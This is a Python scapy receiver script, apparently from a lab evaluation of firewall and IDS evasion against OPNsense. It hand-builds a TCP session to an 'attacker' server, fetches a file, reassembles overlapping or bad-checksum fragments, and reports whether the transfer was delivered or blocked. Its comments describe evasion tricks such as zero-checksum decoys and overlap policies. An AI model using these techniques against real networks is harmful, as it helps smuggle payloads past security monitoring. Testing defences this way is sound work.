#!/usr/bin/env python3
"""Tolerant HTTP receiver for L3 evasion runs (T3/T4/T5).

The DMZ host's Linux stack rejects overlapping fragments, zeroed IP checksums
and protocol-inconsistent fragments before a socket ever sees them, so a plain
curl measures the host, not the firewall. This client reassembles at the IP
layer itself: header checksums are ignored, the protocol field is ignored, and
overlap resolution is a policy choice. What OPNsense forwards is what gets
scored.

Order: start the attacker's server first, then run this on the DMZ host.

With et-hunting selected there is often **no** IDS alert to wait for: those rules
know specific malware families, not arbitrary bodies. A BLOCKED verdict with an
empty eve.json therefore means the transfer stalled, not that a signature fired.

  sudo python3 -I tolerant_recv.py --attacker 192.168.8.129 --gw 10.4.1.1 \
       --out recv_T3R1.bin --expect <sha256> --expect-size 412160 --policy last
"""
import argparse, hashlib, os, random, socket, struct, subprocess, sys, threading, time
from scapy.all import (Ether, IP, Raw, TCP, get_if_hwaddr, getmacbyip, sendp,
                       sniff)


class Stream:
    def __init__(self, a):
        self.a = a
        self.mac = get_if_hwaddr(a.iface)
        self.mac_gw = getmacbyip(a.gw)
        if not self.mac_gw:
            sys.exit("no ARP for gateway %s" % a.gw)
        self.cport = random.randint(20000, 60000)
        self.isn = random.randint(1, 1 << 30)
        self.snd_nxt = self.isn
        self.rcv_nxt = None
        self.est = False
        self.done = False
        self.req = ("GET /x.bin HTTP/1.1\r\nHost: %s\r\n\r\n"
                    % a.attacker).encode()
        self.req_seq = self.isn + 1
        self.req_tries = 0
        self.ooo = {}                 # seq -> bytes, out of order only
        self.received = bytearray()   # contiguous payload, in order
        self.frags = {}               # (src,id) -> parts
        self.stats = dict(frames=0, frags=0, datagrams=0, overlaps=0)
        self.lock = threading.Lock()

    # ---------------------------------------------------------------- send
    def emit(self, flags, payload=b"", seq=None):
        pkt = (Ether(dst=self.mac_gw, src=self.mac) /
               IP(src=self.a.local, dst=self.a.attacker) /
               TCP(sport=self.cport, dport=self.a.port,
                   seq=self.snd_nxt if seq is None else seq,
                   ack=self.rcv_nxt or 0, flags=flags, window=65535) /
               Raw(load=payload))
        sendp(pkt, iface=self.a.iface, verbose=0)

    def syn(self):
        self.emit("S", seq=self.isn)

    def ack(self):
        self.emit("A")

    def send_req(self):
        """All retransmissions reuse req_seq so the server sees one request."""
        self.emit("PA", self.req, seq=self.req_seq)
        self.req_tries += 1
        self.snd_nxt = self.req_seq + len(self.req)

    # ---------------------------------------------------------------- ip layer
    def defrag(self, ip, raw):
        """Return the whole datagram bytes once complete, else None."""
        key = (ip.src, ip.id)
        off = ip.frag * 8
        st = self.frags.setdefault(key, {"p": {}, "last": 0})
        parts = st["p"]
        for o, d in parts.items():
            if o != off and o < off + len(raw) and off < o + len(d):
                self.stats["overlaps"] += 1
                break
        if not ip.flags.MF:
            st["last"] = off + len(raw)
        if os.environ.get("RV_DEBUG"):
            print("FRAG id=%s off=%d len=%d mf=%d src=%s" % (
                ip.id, off, len(raw), bool(ip.flags.MF), ip.src),
                  file=sys.stderr)
        parts[off] = raw
        self.stats["frags"] += 1
        if not st["last"]:
            return None
        end = 0
        for o in sorted(parts):
            if o > end:
                if os.environ.get("RV_DEBUG"):
                    print("GAP id=%s at %d end=%d have=%s" % (
                        ip.id, o, end, sorted(parts)), file=sys.stderr)
                return None
            end = max(end, o + len(parts[o]))
        if end < st["last"]:
            return None
        blob = bytearray(st["last"])
        written = 0
        for o in sorted(parts):
            d = parts[o]
            if self.a.policy == "last":
                blob[o:o + len(d)] = d
            else:
                for i, b in enumerate(d):
                    if o + i >= written:
                        blob[o + i] = b
                written = max(written, o + len(d))
        del self.frags[key]
        self.stats["datagrams"] += 1
        if os.environ.get("RV_DEBUG"):
            print("DBG datagram id=%d len=%d parts=%s" % (
                key[1], len(blob), sorted(parts)), file=sys.stderr)
        return bytes(blob)

    def handle(self, pkt):
        if IP not in pkt:
            return
        ip = pkt[IP]
        # Never take the payload from the parsed layer: on a non-first fragment
        # scapy dissects the middle of the TCP header as if it were the start of
        # one, and re-serialising it changes the length. Slice the wire bytes,
        # bounded by ip.len so Ethernet padding on short frames is excluded.
        frame = bytes(pkt)
        skip = 14 + (4 if pkt[Ether].type == 0x8100 else 0)
        hdr = bytearray(frame[skip:skip + ip.ihl * 4])
        raw = frame[skip + ip.ihl * 4:skip + ip.len]
        # Model the victim's own stack: it drops a datagram whose IP header
        # checksum is wrong before any socket sees it. This is what makes a
        # zero-checksum decoy (T2/T4) invisible to the target while an inline
        # sensor still sees it. Only the IP header is checked -- T3 deliberately
        # ships altered payload bytes under an unchanged TCP checksum.
        with self.lock:
            self.stats["frames"] += 1
            if len(hdr) == ip.ihl * 4:
                saved = hdr[10:12]
                hdr[10:12] = b"\x00\x00"
                total = sum((hdr[i] << 8) + hdr[i + 1]
                            for i in range(0, len(hdr), 2))
                while total >> 16:
                    total = (total & 0xFFFF) + (total >> 16)
                if (~total & 0xFFFF) != struct.unpack("!H", saved)[0]:
                    self.stats.setdefault("badsum", 0)
                    self.stats["badsum"] += 1
                    return
            if not self.est:
                if (ip.proto == 6 and not ip.frag and not ip.flags.MF
                        and len(raw) >= 20 and raw[13] & 0x02):  # SYN-ACK
                    self.est = True
                    self.rcv_nxt = struct.unpack("!I", raw[4:8])[0] + 1
                    self.snd_nxt = self.isn + 1
                    self.ack()
                    self.send_req()
                return
            # only the first fragment carries a TCP header; on any later one
            # raw[13] is file data and must not be read as flags
            if not ip.frag and len(raw) >= 20 and raw[13] & 0x02:  # SYN-ACK retx
                self.ack()                               # same ISN, same ACK
                return
            blob = self.defrag(ip, raw)
            if blob is None or len(blob) < 20:
                return
            if ip.proto == 6 and not self.tcp_ok(ip, blob):
                self.stats["badsum"] = self.stats.get("badsum", 0) + 1
                return
            seq = struct.unpack("!I", blob[4:8])[0]
            flags = blob[13]
            data = blob[(blob[12] >> 4) * 4:]
            if data:
                self.place(seq, data)
                self.ack()
            if flags & 0x01:
                self.done = True

    @staticmethod
    def tcp_ok(ip, blob):
        """Full-segment TCP checksum, as the victim's kernel would do.

        The decoy carries a zeroed transport checksum, so even if something in
        the path repairs the IP checksum and forwards it, the segment is still
        rejected here -- matching what the host stack does.
        """
        if len(blob) < 20:
            return False
        seg = bytearray(blob)
        saved = bytes(seg[16:18])
        seg[16:18] = b"\x00\x00"
        pseudo = (socket.inet_aton(ip.src) + socket.inet_aton(ip.dst)
                  + struct.pack("!BBH", 0, 6, len(seg)))
        data = pseudo + bytes(seg)
        if len(data) % 2:
            data += b"\x00"
        total = sum((data[i] << 8) + data[i + 1] for i in range(0, len(data), 2))
        while total >> 16:
            total = (total & 0xFFFF) + (total >> 16)
        return (~total & 0xFFFF) == struct.unpack("!H", saved)[0]

    def place(self, seq, data):
        if os.environ.get("RV_DEBUG"):
            print("DBG place seq=%d len=%d rcv_nxt=%d" % (seq, len(data),
                                                          self.rcv_nxt),
                  file=sys.stderr)
        # First arrival wins, as on a real host: an already-committed range is
        # skipped and a duplicate of a queued block is ignored instead of
        # overwriting it. Without this a late decoy replaces the real copy.
        if self.rcv_nxt is not None and seq < self.rcv_nxt:
            skip = self.rcv_nxt - seq
            if skip >= len(data):
                return
            data = data[skip:]
            seq = self.rcv_nxt
        if seq in self.ooo:
            return
        self.ooo[seq] = data
        while True:
            want = self.rcv_nxt
            if want not in self.ooo:
                break
            blk = self.ooo.pop(want)
            self.received += blk
            self.rcv_nxt += len(blk)

    def body(self):
        i = self.received.find(b"\r\n\r\n")
        return bytes(self.received[i + 4:]) if i >= 0 else bytes(self.received)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", default="ens33")
    ap.add_argument("--local", default="10.4.1.7")
    ap.add_argument("--attacker", required=True)
    ap.add_argument("--gw", default="10.4.1.1")
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--out", required=True)
    ap.add_argument("--expect", default="")
    ap.add_argument("--expect-size", type=int, default=0)
    ap.add_argument("--policy", choices=("first", "last"), default="last")
    ap.add_argument("--timeout", type=float, default=30.0)
    a = ap.parse_args()

    s = Stream(a)
    # The reply arrives on our ephemeral port, not on --port, so the rule has to
    # match the server's source port. Keyed on dport alone it never matches, the
    # kernel RSTs the SYN-ACK, pf tears the DNAT state down and every later data
    # packet is dropped as unassociated -- silently, with no log anywhere.
    rule = ["iptables", "-I", "INPUT", "-p", "tcp", "--sport", str(a.port),
            "--dport", str(s.cport), "-j", "DROP"]
    subprocess.run(rule, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    threading.Thread(target=lambda: sniff(
        iface=a.iface, filter="src host %s" % a.attacker,   # not "tcp":
        prn=s.handle, store=0), daemon=True).start()

    try:
        time.sleep(0.4)                       # let the capture socket bind
        for _ in range(8):
            s.syn()
            time.sleep(0.4)
            if s.est:
                break
        if not s.est:
            print("VERDICT: BLOCKED (no SYN-ACK)")
            return 1
        deadline = time.time() + a.timeout
        t_req = t_ack = time.time()
        while time.time() < deadline and not s.done:
            time.sleep(0.05)
            # the GET can be eaten by the evasion itself; retry it, and keep
            # ACKing so the server's window does not stall on a lost ACK
            if not s.received and time.time() - t_req > 2 and s.req_tries < 3:
                s.send_req()
                t_req = time.time()
            if time.time() - t_ack > 0.5:
                s.ack()
                t_ack = time.time()
        body = s.body()
        open(a.out, "wb").write(body)
        got = hashlib.sha256(body).hexdigest()
        print("frames=%d frags=%d datagrams=%d overlaps=%d badsum=%d bytes=%d"
              % (s.stats["frames"], s.stats["frags"], s.stats["datagrams"],
                 s.stats["overlaps"], s.stats.get("badsum", 0), len(body)))
        if a.expect_size and len(body) < a.expect_size * 9 // 10:
            print("VERDICT: BLOCKED (only %d of %d bytes)"
                  % (len(body), a.expect_size))
            return 1
        if a.expect and got != a.expect:
            print("VERDICT: DELIVERED but CORRUPTED")
            print("want=%s\ngot =%s" % (a.expect, got))
            return 0
        print("VERDICT: DELIVERED (intact)")
        return 0
    finally:
        subprocess.run(["iptables", "-D", "INPUT", "-p", "tcp", "--sport",
                        str(a.port), "--dport", str(s.cport), "-j", "DROP"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


if __name__ == "__main__":
    sys.exit(main())
